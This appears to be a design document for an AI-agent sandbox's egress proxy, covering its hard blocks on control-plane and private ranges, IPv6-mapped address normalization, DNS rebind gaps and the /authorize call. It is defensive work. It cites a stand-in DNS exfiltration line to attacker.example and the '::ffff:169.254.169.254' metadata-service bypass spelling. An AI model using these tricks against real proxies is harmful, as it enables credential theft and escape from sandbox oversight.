# Egress proxy — what it refuses by itself, and its side of `/authorize`

What the proxy decides for itself: which destinations and which clients it refuses
whatever policy says, and how it asks the control plane about everything else. All of
it is `addon.py`, in this directory, and its tests, `tests/test_egress_addon.py` and
`tests/test_egress_hooks.py`. What the proxy is to the rest of the system stays in the
root, and this file does not repeat it:

- how it is wired in — the compose split, the firewall's governed and standalone
  modes, and why it is the sole egress at the network layer, `DESIGN.md` → "Egress
  proxy — the sole path off-box";
- the fold of every name to its A-label, whose other consumers are the approval card and
  the rules persisted from it, `DESIGN.md` → "One destination, one spelling";
- why the one control network it can reach carries only `/authorize`, `DESIGN.md` →
  "The third net, `authorize-net`";
- what the control plane does with the decisions this proxy takes alone, `DESIGN.md` →
  "Ingesting the decisions the proxy makes alone".

## The relay guard — refused whatever policy says

**Control-plane relay guard (the proxy is the bridge, so the proxy must refuse
it).** The egress proxy is one of three components attached to both `sandbox-net` and
a control network (`authorize-net` — see "The third net" in `DESIGN.md`; it is
deliberately **not** on `control-net`). The others, the MCP gateway and the git
service, carry no relay to turn (`tool-gateway/app.py`; `proxies/git/app.py` dials
one fixed origin, through this proxy); this one does, so segmentation alone does **not**
isolate the agent from the control plane — the proxy could in principle relay a
connection onto that network. It therefore hard-refuses any destination that names
a control-plane host (`control-plane`, `control-plane-ui`) or resolves into **any**
control subnet — every network the control plane is homed on, not only the one this
proxy can route to, because unroutability is a property of the compose file that the
addon cannot verify. The name and literal-IP checks run **before** any policy /
permanent-lifeline / port check; the resolve runs only once policy has allowed the
name (below). The
list is `FORBIDDEN_CIDRS_DEFAULT` in `proxies/egress/addon.py` and is deliberately
not restated here; `tests/test_topology.py` holds it equal to the real subnets, and
`_forbidden_reason` is the check (`EGRESS_FORBIDDEN_HOSTS` / `EGRESS_FORBIDDEN_CIDRS`).
Because no outcome of policy overrides it, no rule, human approval, or change to the
port allowlist can widen it, and a public name whose DNS is pointed at a control
subnet is caught by the resolve step. This makes the
AGENTS.md invariant ("the agent must never reach the control plane") independently
enforced at the one place segmentation cannot cover; `boundary-check.sh` asserts the
proxy 403s a control-plane host and a literal IP in every control subnet, each in
its dotted-quad and its IPv4-mapped-IPv6 spelling — the second list has to gain
whatever the first gains, since only the mapped probe can catch a regression of the
address-family bypass. And the
damage a bypass could do is bounded by the API-surface split (in `DESIGN.md`): the
network the proxy can reach carries only `/authorize`, so even a total bypass reaches
a listener that cannot approve a held request.

The same guard also hard-blocks the **private / special-use ranges** —
cloud-metadata / link-local (`169.254.0.0/16`), loopback (`127.0.0.0/8`), RFC1918
(`10/8`, `172.16/12`, `192.168/16`), `0.0.0.0/8` (`connect(0.0.0.0)` reaches
localhost on Linux — loopback under another spelling), CGNAT/overlay
(`100.64.0.0/10`), protocol-assignment and benchmarking (`192.0.0.0/24`,
`198.18.0.0/15`), and multicast/reserved/broadcast (`224.0.0.0/4`, `240.0.0.0/4`),
plus their IPv6 equivalents — via a
separate `EGRESS_PRIVATE_CIDRS` set (checked by the same two halves). The
proxy's default route is egress-net, a masquerading bridge with a path to the
cloud instance-metadata service (a credential-theft target), the Docker host, and
the host's internal network; without a hard block, reaching those would rest
solely on the default-deny allowlist, so a single mistaken rule or human approval
could turn the proxy into an SSRF pivot. The proxy's only legitimate upstreams are
public hosts (sibling data-plane services are reached by the agent *directly* on
sandbox-net, never through the proxy), so blocking every private range costs
nothing; RFC1918 `172.16/12` also transitively covers control-net and sandbox-net.
Kept a *separate* env from `EGRESS_FORBIDDEN_CIDRS` so the control-net guard's
fail-closed startup assertion stays specifically about control-net. Override
`EGRESS_PRIVATE_CIDRS` (narrow, don't empty) only for a deployment that
legitimately proxies to a private target such as an internal package mirror.
`boundary-check.sh` asserts the proxy 403s `169.254.169.254`.

*Why the resolve waits for an allow.* A name is a channel. The proxy's resolver is
recursive, so resolving a name the sandbox sent reaches the authoritative server of
whoever owns the domain: `CONNECT <encoded-data>.attacker.example:443` carries data
out in the query alone, whatever policy then says, and holding the name does not
bound it, since every request would resolve before its own `/authorize`. So the
resolve runs only for a name policy has allowed (`_forbidden_resolved`), and a held,
refused or control-plane-down name never reaches DNS from the proxy: the hook refuses
it before mitmproxy dials anything. The one failure Python raises before handing a
name to the resolver, a name the `idna` codec cannot encode, is checked with the
static half, and so is a name over 253 characters, so neither reaches policy.
The cost: a name the proxy can resolve into a forbidden range, most often a sibling
service such as `tool-gateway` sent on `:443`, is put to policy first and can raise a
card that an allow will not make dialable; it used to be an instant 403. That instant
403 also told the agent which names resolve to internal addresses, and that signal is gone.

*A destination, not a string — spelling normalization (fixed bug, keep the
regression tests).* Both hard-blocked sets are lists of **IP ranges**, but what
arrives is a **hostname field**, and the two are only equivalent after
normalization. The guard therefore lowercases, strips a trailing FQDN dot, strips
the brackets an IPv6 literal wears in an authority (`[::1]`), and — the part that
was missing — folds the IPv6 forms that carry an **embedded IPv4 address** down to
the v4 address they actually dial: v4-mapped (`::ffff:a.b.c.d`), the deprecated
v4-compatible (`::a.b.c.d`), NAT64 (`64:ff9b::/96`) and 6to4 (`2002::/16`); see
`_embedded_ipv4` / `_blocked_cidr`. Only a name's length is measured before that
normalization, on the name as policy and the card would get it. Without the IPv4
fold, `::ffff:169.254.169.254` was **the metadata service under a spelling neither
deterministic branch recognized**
— `ipaddress` containment never crosses address families, so it matched none of
the v4 ranges, and the resolve branch was no help because `getaddrinfo` returns the
same mapped form straight back, while `connect()` on a v4-mapped address delivers
to the v4 host. It was reachable in practice because metadata serves on `:80`,
already a permitted HTTP port; only the host policy's default-deny stood behind
it, which is exactly the "one mistaken rule or approval" case this guard exists to
remove. Teredo (`2001::/32`) is deliberately *not* folded — its embedded v4 is the
client's own NAT, not a destination anything delivers to. The fold is precise
rather than a blanket v6 ban: `::ffff:8.8.8.8` still goes to policy like any other
host. `boundary-check.sh` now probes the **mapped** spelling of both control-net
and metadata alongside the dotted-quad ones — the dotted-quad probes passed
throughout this bug, so they cannot catch its return.

*Defense-in-depth, not the sole control — and honest about the resolve branch.*
The hostname and literal-IP checks are **deterministic** (decided from the request
alone); the resolve branch is **best-effort** — it depends on a DNS lookup, so it
carries a TOCTOU/rebind gap (mitmproxy re-resolves when it dials) and can be
skipped on resolution failure (logged, returns "not forbidden" — safe, because an
unresolvable name is also undialable, and reaching the control plane is prevented
first by topology and by the port gate: the control plane listens on `:8090`, `:8091`,
`:8092` and `:8093` while CONNECT/HTTP are gated to `:443`/`:80`, so a rebound name is dialed
on a port nothing serves). **That last bound covers the control plane and nothing
else** — the other destinations this guard exists to refuse (the metadata IP, the
Docker host, the LAN) answer on the very `:80`/`:443` the port gate permits, so for
those the rebind gap is bounded by none of the above. It is carried as a known open
finding in `SECURITY.md` rather than claimed as closed here.
To keep the guard from being *silently* disabled by
misconfiguration, `load()` calls `_assert_guard_configured()`, which **fails
closed at startup** (refuses to run) if `EGRESS_FORBIDDEN_CIDRS` is empty — an
empty CIDR set would drop both the literal-IP and resolve branches, leaving only
exact-hostname matching. The durable fix for the residual rebind gap was never to
keep hardening the DNS check but to **cap the blast radius of any bypass**, and
that is now built: the API surface is split, so a bypass reaches a listener that
can only *query* `/authorize` and can never self-approve through the management
API — see "the third net, `authorize-net`" in `DESIGN.md`.

## A control-plane client

The egress proxy is now a **control-plane client** rather than a static-allowlist
enforcer: on every connection it calls `POST /authorize {host, ...}`, which
returns the decision **and** records the audit row in one call — so policy and
audit share the round-trip, and there is no client-side cache (an operator rule
edit applies to the very next connection). The call runs in a dedicated thread
pool (`_AUTHORIZE_EXECUTOR`, sized by `AUTHORIZE_WORKERS` in `addon.py`, with no
new dependency) rather than asyncio's default executor, so it never blocks
mitmproxy's event loop. The pool is at least twice `CONTROL_MAX_WAITERS`
(`tests/test_topology.py` holds the ratio), keeping half for fast decisions when
every hold slot is taken, and leaving the default executor free for the
lifeline's DNS lookups (`_forbidden`'s resolve and mitmproxy's dial) so neither
held calls nor a hung control plane can delay it. The canonical allow policy now
lives at `policies/egress-allowlist.txt`
(the control plane seeds SQLite from it on first boot, idempotently); the proxy
no longer bakes or reads an allowlist file. Two deliberate properties: (1) the
**permanent lifeline** (Anthropic API/auth) is allowed by a *local* check in the
proxy *before* the control plane is consulted, so a control-plane outage never
bricks Anthropic's lifeline — though the port gate runs before it, so an
`EGRESS_CONNECT_PORTS` without 443 refuses to start while the lifeline is on
(`_assert_lifeline_port`); (2) everything else **fails closed** — if the control
plane is unreachable or times out, the request is denied and audited locally. That
second property has to include the proxy's own errors: mitmproxy answers an
exception in an addon hook by logging it and letting the flow proceed, so an
unhandled error anywhere in a hook is a request dialled ungoverned and unaudited.
Every hook is therefore wrapped to refuse the flow and write a local deny row on
any exception (`_fail_closed` in `proxies/egress/addon.py`).

**Two refusal shapes: an answer, or nobody decided.** A deny from `/authorize` carries
`refusal`: `policy` for a rule, a human rejection, a field the store cannot record, a
request with no client or a global hold cap at 0 or below, which refuses every hold and
so never clears, `unanswered` for a hold that expired (every waiter on the card, not
only the one that won the expiry), `busy` for a hold a full cap refused; the proxy adds
`unavailable` when it cannot reach or read the control plane. `_deny` answers `policy` with the 403 and
body it always had, and the other three with a 503, `Retry-After: 60` and a body
naming which and ending "retry later". Every refusal the proxy makes alone (a refused
client, the relay guard, the port gate, a resolve into a forbidden range, a crashed
hook) is `policy`: a bug is not a wait. So is a 4xx from the control plane: it refused
the question as asked, and the same question again gets the same answer. That takes in
a deployment fault that answers 4xx, such as a wrong `EGRESS_CONTROL_PLANE_URL`'s 404
or the 403 a proxy outside the admitted network gets: every governed request is then
refused, its row is not marked as an outage, and the status in the row's reason is what
tells the two apart. A long URL or method is not a way to a 4xx, since `_authorize` cuts
both in what it sends and says so in them; the limits, and why they fit the control
plane's body cap, are at `REQUEST_URL_MAX` and `REQUEST_METHOD_MAX` in
`proxies/egress/addon.py`. The proxy's own audit line is cut too, further out: `_audit`
cuts and marks each long string field (`AUDIT_FIELD_MAX`, same file), so a request's
length cannot make the line one the control plane's ingest skips, at the price that the
local stream does not keep a very long URL whole. A deny with no
`refusal`, or one the proxy does not know, is read as `policy`, so a control plane that
names none refuses as it always did and nothing is told to retry on a guess; the price
is that a missing kind hides a wait as an answer, which is why the tests in
`tests/test_egress_hooks.py` pin each path.
No body carries the control plane's reason or the rule; the audit row is the record.

The 403 also carries `x-proxy-error: blocked-by-allowlist`, which Claude Code's
WebFetch turns into "Access to <host> is blocked by the network egress proxy". That
is undocumented behaviour (`NOTES.md` → "What a client shows of the proxy's two
refusals" names the version); a release that drops it falls back to the generic
message every other refusal gets, which the agent's instructions already treat as
retry-once. Only the 403 carries it, so a site's own 403 never reads as the proxy's.
What the 503 costs: a client that retries it by itself after an expiry raises a new
card per retry, each holding its full window up to the hold caps, so the operator can
see repeated cards for one host. Which clients retry, and how often, is in the same
`NOTES.md` section. WebFetch, measured there, gives up on a silent connection well
inside the hold window, so a fresh hold reaches it as a timeout, not as the 503. The
instructions' retry after a minute joins the still-pending card rather than raising a new
one, and its own limit ends near the card's expiry, so it may see a timeout or the 503
(which that section's table shows WebFetch reporting as `proxy refused the connection`).
A retry started after the expiry raises one more card.

**The lifeline is scoped by client, and it is the only allow here that is.**
Beyond it and the clients refused outright (next section), this proxy does not decide
by client: it asks the policy authority, which does. The lifeline is the one allow that
skips that call, so who is asking has to be part of it — its justification names its
own scope, *the agent class*, and only sandbox-net's sandbox pool runs agents — the
tool gateway, the git service and the llm share the network, pinned below the pool.
That class is every
cloud agent tier, so the lifeline is wider than the one tier whose model it serves:
another tier reaches Anthropic's hosts unheld too, a consequence `DESIGN.md` → "Every
cloud agent tier shares the agent class" accepts. Since
`mcp-net`, this proxy also serves MCP server containers, which hold credentials and
never talk to Anthropic, and since `git-egress-net` the git service, class `git`; a
host-only check would hand them the sole egress path nothing holds and the control
plane never records. Enforced by `_is_lifeline` in
`proxies/egress/addon.py` against `EGRESS_LIFELINE_CIDRS`, whose default
`tests/test_topology.py` holds equal to that pool (sandbox-net's `ip_range`).
Emptying it fails the safe way — no client qualifies and every host becomes the
control plane's call — which is why, unlike `EGRESS_FORBIDDEN_CIDRS`, emptying it
carries no startup assertion.

## Clients refused whatever policy says

The infra that shares a network with this proxy and needs no egress is refused before
any other check: the tool gateway on both its legs, the git service's `sandbox-net`
leg, the llm, the task registry and the control plane's `authorize-net` leg. Left to
policy, a rule for class `mcp` would let the registry and the gateway out, and one
approval any of them. The list is `REFUSED_CLIENTS_DEFAULT` in
`proxies/egress/addon.py` (`EGRESS_REFUSED_CLIENTS`), the check `_refused_client`. The
refusal is the `policy` 403, raises no card, and is audited as the proxy's other local
denials are.

- **Addresses, though a class is a network** (`DESIGN.md` → "Policy is scoped to a
  client class"). `sandbox-net` and `mcp-net` also carry clients that do need egress, so
  a network cannot tell the infra apart. An address-keyed *allow* would pass to the next
  tenant of the address; an address-keyed refusal fails closed there. Each address is a
  compose pin, and `tests/test_topology.py` derives the list from compose: a service
  newly pinned on one of this proxy's networks fails until it is listed or named as an
  egress client, as the git service's `git-egress-net` leg is.
- **First, so the reason is the client's.** What the client asked for does not matter,
  so its audit row never reads as a relay or port refusal.
- **An empty list refuses to start,** in `_assert_guard_configured`: it would put these
  services back to policy, which fails open. To refuse nobody, set an address nothing
  uses. Renumbering compose means changing the default or setting the override in
  compose's `environment`: the same test holds the value in force there to the pins. It
  cannot see an override made anywhere else.
